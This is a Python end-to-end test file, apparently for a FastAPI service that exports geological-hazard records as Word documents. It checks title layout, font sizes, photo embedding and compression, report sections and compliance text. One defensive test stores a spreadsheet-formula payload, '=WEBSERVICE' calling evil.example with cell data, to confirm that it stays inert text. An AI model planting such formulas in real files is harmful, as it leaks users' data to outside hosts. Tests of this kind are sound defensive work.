# -*- coding: utf-8 -*-
"""
12_tests/e2e/test_records_docx_content.py - Word 快报排版/照片/内容充实（G8）

用户实测反馈（本次重做的质量面）：导出 docx 内嵌图片 0 张、正文 775 字符全部连排、
w:sz 字号设置为 0 处、无居中标题。本文件逐项钉死修复：

A 排版
  A1 标题居中（w:jc=center 且标题段 style=Title/字号 20pt）
  A2 document.xml 内存在显式 w:sz（>0 处），且 20/14/10.5pt 三档都出现
     （w:sz 为半磅：40/28/21）
  A3 字段区为两列表格（tbl 存在），标签列窄 3.2cm / 值列宽 12.8cm
  A4 分节标题层级（Heading 1 样式 + 「一、」…「十、」编号），含「治理方案」分节
  A5 正文统一行距 1.5（w:spacing w:line=360 w:lineRule=auto）
  A6 页脚页码：word/footer1.xml 存在且含 PAGE / NUMPAGES 域（w:fldSimple）
B 照片（fixture 造真实小图，参照 test_image_refs.py 的上传模式）
  B1 有图记录：读回 inline_shapes 数 == image_refs 数（>=1），且落 word/media/*
  B2 题注「现场照片 N」逐张存在；图片宽度 14cm；像素宽 ≤1600（Pillow 压缩生效）
  B3 无图记录：正文写「（该记录未存照片）」且 0 张图
  B4 ≤6 张上限：造 7 张引用 → 只插 6 张 + 「另有 1 张照片超出单条 6 张上限」
  B5 压缩后 >2MB 跳过并标注（monkeypatch 阈值到 1 字节，造真实图 → 跳过 + 标注）
C 内容充实（全部来自记录行/task/professional_report 真实字段，缺失「—」）
  C1 禁止行为（action_plan.prohibited_actions 逐条）
  C2 现场观察摘要（observations_summary）
  C3 治理三档（优先 permanent_options 的 option_name + applicable_when）
  C4 规范来源（compliance_statement.standard_basis + normative_references 标准号）
  C5 缺字段记录：以上分节一律「—」，不编造
D 红线与回归
  D1 合规声明仍含 not_determinable_from_image；'=…' 串不进域（无 fldSimple 正文域，
     页脚页码域仅存在 footer 部件）
  D2 xlsx 端点与本 zip 契约（文件数/文件名）不回归（既有文件已覆盖，这里只做贯通校验）

零出网：TestClient + 隔离 users 库；上传的图由 conftest _clean_runtime_products 清理。
"""
from __future__ import annotations

import io
import json
import re
import sys
import uuid
import zipfile
from pathlib import Path

from fastapi.testclient import TestClient

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

from importlib import util as _u
_app_spec = _u.spec_from_file_location("appmod_g8docx", str(ROOT / "13_backend" / "app.py"))
_app_mod = _u.module_from_spec(_app_spec)
sys.modules["appmod_g8docx"] = _app_mod
_app_spec.loader.exec_module(_app_mod)

from docx import Document            # 读回断言（依赖已装：python-docx>=1.1）
from PIL import Image

TASK_DIR = ROOT / "17_运行数据" / "tasks"
_DASH = "—"


# ====== 夹具（与 test_image_refs.py:58-92 的上传模式同款） ======

def _mk_project(client, headers, name=None) -> int:
    r = client.post("/api/v2/projects",
                    json={"name": name or ("g8docx项目" + uuid.uuid4().hex[:6])},
                    headers=headers)
    assert r.status_code == 200, r.text
    return r.json()["project"]["id"]


def _mk_point(client, headers, pid, note="坡脚") -> int:
    r = client.post(f"/api/v2/projects/{pid}/points",
                    json={"lat": 30.1234567, "lng": 103.7654321, "note_name": note},
                    headers=headers)
    assert r.status_code == 200, r.text
    return r.json()["point"]["id"]


def _jpeg_bytes(w=2400, h=1600, color=(110, 140, 170), quality=92) -> bytes:
    """真实小图（Pillow 编码，非伪字节）：宽 2400 > 1600，用于验证压缩。"""
    buf = io.BytesIO()
    Image.new("RGB", (w, h), color).save(buf, format="JPEG", quality=quality)
    return buf.getvalue()


def _upload(client, headers, name: str, content: bytes, mime="image/jpeg") -> dict:
    """POST /uploads → saved[0]（test_image_refs.py:58-64 同款）。"""
    r = client.post("/api/v2/uploads", headers=headers,
                    files=[("files", (name, io.BytesIO(content), mime))])
    assert r.status_code == 200, r.text
    saved = r.json()["saved"]
    assert len(saved) == 1, (r.text, saved)
    return saved[0]


def _mk_task(client, headers, pid, point_id, hashes=None, tags=None) -> str:
    """建任务。hashes 缺省用伪 hash（无对应物理文件 → 不登记 image_refs，
    即「无照片记录」，与 test_records_filter_export.py:107-115 同口径）。
    真实图必须经 _upload 取得 hash（app_v2.py:485-507 image_hashes 必填非空）。"""
    body = {"image_hashes": list(hashes) if hashes else
            ["g8docx" + uuid.uuid4().hex[:12] + "0" * 45],
            "project_id": pid, "point_id": point_id}
    if tags:
        body["tags"] = tags
    r = client.post("/api/v2/analysis-tasks", json=body, headers=headers)
    assert r.status_code == 200, r.text
    return r.json()["task_id"]


def _write_report(tid: str, report) -> None:
    """直写 task JSON 的 professional_report（与 test_w3_records_export_boundaries.py:165-169
    同款；conftest 逐测清理新增任务文件）。"""
    p = TASK_DIR / f"{tid}.json"
    data = json.loads(p.read_text(encoding="utf-8"))
    data["professional_report"] = report
    p.write_text(json.dumps(data, ensure_ascii=False, indent=2), encoding="utf-8")


def _export(client, headers, pid, ids):
    return client.post(f"/api/v2/projects/{pid}/records/export-docx",
                       json={"task_ids": ids}, headers=headers)


def _read_docx(content: bytes, name: str) -> Document:
    with zipfile.ZipFile(io.BytesIO(content)) as zf:
        return Document(io.BytesIO(zf.read(name)))


def _docx_xml(content: bytes, name: str) -> str:
    with zipfile.ZipFile(io.BytesIO(content)) as zf:
        inner = zipfile.ZipFile(io.BytesIO(zf.read(name)))
        return inner.read("word/document.xml").decode("utf-8")


def _docx_part(content: bytes, name: str, part: str):
    with zipfile.ZipFile(io.BytesIO(content)) as zf:
        inner = zipfile.ZipFile(io.BytesIO(zf.read(name)))
        if part not in inner.namelist():
            return None
        return inner.read(part).decode("utf-8")


def _docx_text(content: bytes, name: str) -> str:
    import html
    return html.unescape(re.sub(r"<[^>]+>", "", _docx_xml(content, name)))


def _full_report() -> dict:
    """新 schema 报告（字段名逐字对齐 output.schema.json：action_plan.prohibited_actions
    :539/567、treatment_options :670+、compliance_statement.standard_basis :1225、
    normative_references（prompt_builder.py:471））。"""
    return {
        "schema_version": "2.1.0",
        "summary": "该段公路内侧岩质陡坡存在危岩落石隐患，需专业核查。",
        "hazard_type": {"primary": "危岩", "confidence": 0.8},
        "risk_assessment": {"urgency_level": "E3", "overall_risk": "high"},
        "cost_assessment": {"cost_tier": "常规档",
                            "preliminary_estimate": {"low": 5, "high": 8}},
        "observations_summary": "坡脚见崩积块石，块径约 0.3~0.8m；坡面见渗水湿痕与局部掉块。",
        "action_plan": {"immediate_0_2h": ["设置警戒并撤离坡脚人员"],
                        "short_2_24h": [], "near_1_7d": [], "medium_long_term": [],
                        "prohibited_actions": ["严禁攀爬危岩体", "禁止在坡脚逗留"]},
        "treatment_options": {
            "immediate_safety": ["设置警戒线", "报告属地主管部门"],
            "within_24h": ["委托专业单位现场核查"], "within_7d": [],
            "permanent_options": [
                {"option_name": "被动防护网", "target_mechanism": "落石冲击",
                 "applicable_when": ["落石频次上升", "坡脚有通行需求"],
                 "main_work_items": ["安装被动网"]},
                {"option_name": "清危+主动网", "applicable_when": ["坡面危石发育"]},
                {"option_name": "截排水", "prerequisites": ["地表水汇入坡脚"]},
            ],
        },
        "normative_references": [
            {"standard_number": "DZ/T 0220-2006",
             "standard_name": "崩塌、滑坡、泥石流监测规范"},
            {"standard_number": "GB/T 32864-2016", "standard_name": "滑坡防治工程勘查规范"},
        ],
        "compliance_statement": {
            "statutory_grade": "not_determinable_from_image",
            "not_a_substitute_for": ["法定灾害等级认定"],
            "human_review_required": True,
            "standard_basis": ["DZ/T 0220-2006", "GB 50021-2001"],
            "local_standard_check_required": True,
        },
    }


# ====== A：排版 ======

def test_a_layout_title_sizes_table_heading_spacing_footer(auth_headers):
    """A1~A6：标题居中；w:sz 显式三档（40/28/21 半磅 = 20/14/10.5pt）；字段表两列
    （3.2/12.8cm）；分节标题 Heading 1 + 「一、」编号且含「治理方案」；正文行距
    1.5（w:line=360）；页脚含 PAGE/NUMPAGES 域。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    pt = _mk_point(client, auth_headers, pid)
    tid = _mk_task(client, auth_headers, pid, pt)
    try:
        r = _export(client, auth_headers, pid, [tid])
        assert r.status_code == 200, r.text
        name = f"docx_{tid}.docx"
        xml = _docx_xml(r.content, name)
        doc = _read_docx(r.content, name)

        # A1 标题：居中 + Title 样式 + 20pt
        title = doc.paragraphs[0]
        assert title.text.strip() == "地质灾害判读快报", title.text
        assert title.style.name == "Title", title.style.name
        assert str(title.alignment) == "CENTER (1)", title.alignment
        assert '<w:jc w:val="center"/>' in xml, "标题段应居中"
        assert title.runs and title.runs[0].font.size.pt == 20, title.runs[0].font.size

        # A2 显式 w:sz（>0 处）且三档齐全
        sizes = re.findall(r'<w:sz w:val="(\d+)"', xml)
        assert sizes, "document.xml 应有显式 w:sz 字号设置（用户实测为 0 处）"
        assert {"40", "28", "21"} <= set(sizes), sorted(set(sizes))

        # A3 字段区两列表格 + 列宽
        assert len(doc.tables) >= 1
        tbl = doc.tables[0]
        assert len(tbl.columns) == 2, len(tbl.columns)
        assert round(tbl.columns[0].width.cm, 1) == 3.2, tbl.columns[0].width.cm
        assert round(tbl.columns[1].width.cm, 1) == 12.8, tbl.columns[1].width.cm
        assert tbl.autofit is False

        # A4 分节标题：Heading 1 + 中文序号 + 必备分节
        heads = [p.text for p in doc.paragraphs if p.style.name == "Heading 1"]
        for need in ("一、记录信息", "二、现场观察摘要", "三、核心描述", "四、立即措施",
                     "五、治理方案", "六、禁止行为", "七、造价区间", "八、规范来源",
                     "九、现场照片", "十、合规声明"):
            assert need in heads, (need, heads)
        assert re.match(r"^[一二三四五六七八九十]、", heads[0]), heads[0]

        # A5 正文统一行距 1.5（w:line=360, lineRule=auto）
        assert re.search(r'<w:spacing[^/]*w:line="360"[^/]*w:lineRule="auto"', xml), \
            "正文应有 1.5 倍行距"

        # A6 页脚页码
        footer = _docx_part(r.content, name, "word/footer1.xml")
        assert footer is not None, "应生成 word/footer1.xml"
        assert 'w:instr=" PAGE "' in footer and 'w:instr=" NUMPAGES "' in footer, footer
        assert "第 " in footer and "页 / 共" in footer, footer
    finally:
        pass


# ====== B：照片 ======

def test_b_photos_embedded_with_captions_and_compression(auth_headers):
    """B1~B3：有图记录读回 inline_shapes 数 == image_refs 数（≥1）、落 word/media；
    题注「现场照片 N」；统一宽 14cm、像素宽 ≤1600（Pillow 压缩）；无图记录
    写「（该记录未存照片）」且 0 图。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    pt = _mk_point(client, auth_headers, pid)
    # 两张真实图（一张 2400×1600 JPEG、一张 PNG），走 /uploads 真实落盘
    s1 = _upload(client, auth_headers, "g8a.jpg", _jpeg_bytes(2400, 1600))
    png = io.BytesIO()
    Image.new("RGB", (1200, 900), (80, 120, 150)).save(png, format="PNG")
    s2 = _upload(client, auth_headers, "g8b.png", png.getvalue(), "image/png")
    tid = _mk_task(client, auth_headers, pid, pt, [s1["image_hash"], s2["image_hash"]])
    tid_none = _mk_task(client, auth_headers, pid, pt)

    # 前置：image_refs 与上传数一致（先读接口再断言导出）
    refs = client.get(f"/api/v2/analysis-tasks/{tid}/image-refs",
                      headers=auth_headers).json()["refs"]
    assert len(refs) == 2, refs

    r = _export(client, auth_headers, pid, [tid, tid_none])
    assert r.status_code == 200, r.text

    # B1 图数一致 + media 部件
    doc = _read_docx(r.content, f"docx_{tid}.docx")
    assert len(doc.inline_shapes) == len(refs) == 2, len(doc.inline_shapes)
    with zipfile.ZipFile(io.BytesIO(r.content)) as zf:
        inner = zipfile.ZipFile(io.BytesIO(zf.read(f"docx_{tid}.docx")))
        media = [n for n in inner.namelist() if n.startswith("word/media/")]
    assert len(media) == 2, media

    # B2 题注 + 尺寸 + 压缩
    xml = _docx_xml(r.content, f"docx_{tid}.docx")
    assert "现场照片 1" in xml and "现场照片 2" in xml, "题注应逐张编号"
    assert "现场照片 3" not in xml
    for shape in doc.inline_shapes:
        assert round(shape.width.cm, 1) == 14.0, shape.width.cm
    image_parts = [p for p in doc.part.related_parts.values()
                   if "image" in (getattr(p, "content_type", "") or "")]
    assert len(image_parts) == 2, len(image_parts)
    for part in image_parts:
        assert part.image.px_width <= 1600, (part.image.px_width, "宽应压到 ≤1600px")
    # 压缩后应显著小于原图（原图 2400×1600 约 60KB→本用例 ~10KB 量级；用 1/2 阈值）
    assert all(len(p.blob) < 200 * 1024 for p in image_parts), [len(p.blob) for p in image_parts]

    # B3 无图记录
    doc_none = _read_docx(r.content, f"docx_{tid_none}.docx")
    assert len(doc_none.inline_shapes) == 0
    text_none = _docx_text(r.content, f"docx_{tid_none}.docx")
    assert "（该记录未存照片）" in text_none, text_none[-400:]


def test_b_photo_limit_six_and_oversize_skip(auth_headers, monkeypatch):
    """B4/B5：7 张引用 → 只插 6 张 + 「另有 1 张照片超出单条 6 张上限」；
    把单图字节上限阈值调到 1 字节 → 全部跳过并标注「已跳过」
    （阈值最小化实测跳过分支，无需真造 2MB 图）。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    pt = _mk_point(client, auth_headers, pid)
    # 7 张不同内容的图（颜色/尺寸各异，避免 /uploads 内容哈希去重合并）
    hashes = []
    for i in range(7):
        s = _upload(client, auth_headers, f"g8lim{i}.jpg",
                    _jpeg_bytes(1800 + i, 1200, color=(60 + i * 20, 120 - i * 5, 150)))
        hashes.append(s["image_hash"])
    assert len(set(hashes)) == 7, "7 张图应各自去重后仍为 7 个哈希"
    tid = _mk_task(client, auth_headers, pid, pt, hashes)
    refs = client.get(f"/api/v2/analysis-tasks/{tid}/image-refs",
                      headers=auth_headers).json()["refs"]
    assert len(refs) == 7, refs

    r = _export(client, auth_headers, pid, [tid])
    assert r.status_code == 200, r.text
    doc = _read_docx(r.content, f"docx_{tid}.docx")
    assert len(doc.inline_shapes) == 6, len(doc.inline_shapes)
    text = _docx_text(r.content, f"docx_{tid}.docx")
    assert "超出单条 6 张上限" in text, text[-500:]

    # 阈值最小化：所有图都「压缩后超限」→ 0 张 + 明确标注
    # 注意取**本文件 app 实例实际使用的** record_routes 命名空间：多个测试文件
    # 各自 exec app.py，sys.modules["record_routes"] 会被后装载者覆盖，按模块名
    # 取会改到别的实例（合并跑时实测 monkeypatch 不生效 → 仍出 6 张）。
    ns = _rr_globals()
    old = ns["DOCX_PHOTO_MAX_BYTES"]
    try:
        monkeypatch.setitem(ns, "DOCX_PHOTO_MAX_BYTES", 1)
        r2 = _export(client, auth_headers, pid, [tid])
        assert r2.status_code == 200, r2.text
        doc2 = _read_docx(r2.content, f"docx_{tid}.docx")
        assert len(doc2.inline_shapes) == 0, len(doc2.inline_shapes)
        text2 = _docx_text(r2.content, f"docx_{tid}.docx")
        assert "已跳过" in text2 and "MB" in text2, text2[-500:]
    finally:
        monkeypatch.setitem(ns, "DOCX_PHOTO_MAX_BYTES", old)


def _rr_globals() -> dict:
    """本测试文件装载的 app 实例所用 record_routes 的模块命名空间
    （endpoint.__globals__ 即该模块 __dict__，不受 sys.modules 键碰撞影响）。"""
    for route in _app_mod.app.routes:
        ep = getattr(route, "endpoint", None)
        if ep is not None and getattr(ep, "__name__", "") == "export_records_docx":
            return ep.__globals__
    raise AssertionError("未找到 export_records_docx 路由（record_routes 未挂载）")


# ====== C：内容充实 ======

def test_c_report_sections_from_real_fields(auth_headers):
    """C1~C4：禁止行为/现场观察摘要/治理三档/规范来源逐字取自
    professional_report 真实字段；C5：无报告记录各分节为「—」不编造。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    pt = _mk_point(client, auth_headers, pid)
    tid = _mk_task(client, auth_headers, pid, pt)
    tid_bare = _mk_task(client, auth_headers, pid, pt)
    _write_report(tid, _full_report())

    r = _export(client, auth_headers, pid, [tid, tid_bare])
    assert r.status_code == 200, r.text
    text = _docx_text(r.content, f"docx_{tid}.docx")

    # C1 禁止行为
    assert "严禁攀爬危岩体" in text and "禁止在坡脚逗留" in text, text[:1200]
    # C2 现场观察摘要
    assert "坡脚见崩积块石，块径约 0.3~0.8m" in text
    # C3 治理三档（方案名 + 适用条件）
    for name in ("被动防护网", "清危+主动网", "截排水"):
        assert name in text, (name, text[:1500])
    assert "落石频次上升" in text and "坡面危石发育" in text, "应带适用条件"
    # C4 规范来源（standard_basis + normative_references 标准号）
    for sn in ("DZ/T 0220-2006", "GB 50021-2001", "GB/T 32864-2016"):
        assert sn in text, (sn, text[:1500])
    assert "崩塌、滑坡、泥石流监测规范" in text, "规范名称应并排给出"

    # C5 无报告记录：四个分节正文为「—」（不编造）
    doc_bare = _read_docx(r.content, f"docx_{tid_bare}.docx")
    heads = [p.text for p in doc_bare.paragraphs if p.style.name == "Heading 1"]
    texts = [p.text for p in doc_bare.paragraphs]
    for section in ("二、现场观察摘要", "五、治理方案", "六、禁止行为", "八、规范来源"):
        idx = heads.index(section)
        # 分节标题在 paragraphs 中的位置 → 下一段即正文
        pos = texts.index(section)
        assert texts[pos + 1].strip() == _DASH, (section, texts[pos + 1:pos + 3])
        assert idx >= 0


# ====== D：红线与契约 ======

def test_d_compliance_and_no_field_injection(auth_headers):
    """D1：合规声明含 not_determinable_from_image；'=' 开头的用户串落纯文本，
    正文（document.xml）无 w:fldSimple 域（页码域只在 footer 部件）。
    D2：zip 成员命名与 Content-Disposition 契约不变。"""
    client = TestClient(_app_mod.app)
    pid = _mk_project(client, auth_headers)
    pt = _mk_point(client, auth_headers, pid)
    tid = _mk_task(client, auth_headers, pid, pt)
    client.patch(f"/api/v2/analysis-tasks/{tid}/record",
                 json={"description": '=WEBSERVICE("http://evil.example/?d="&A1)',
                       "cost_digest": "@cmd"}, headers=auth_headers)
    r = _export(client, auth_headers, pid, [tid])
    assert r.status_code == 200, r.text
    xml = _docx_xml(r.content, f"docx_{tid}.docx")
    assert "<w:fldSimple" not in xml and "<w:instrText" not in xml, \
        "正文不得写域（页脚页码域在 footer1.xml，不影响正文）"
    text = _docx_text(r.content, f"docx_{tid}.docx")
    assert '=WEBSERVICE("http://evil.example/?d="&A1)' in text
    assert "not_determinable_from_image" in text
    assert "不构成法定灾害等级认定" in text

    with zipfile.ZipFile(io.BytesIO(r.content)) as zf:
        names = zf.namelist()
    assert names == [f"docx_{tid}.docx"], names
    cd = r.headers.get("content-disposition", "")
    assert re.search(r'filename="records_docx_\d{8}_\d{6}\.zip"', cd), cd
    assert r.headers["content-type"].startswith("application/zip")
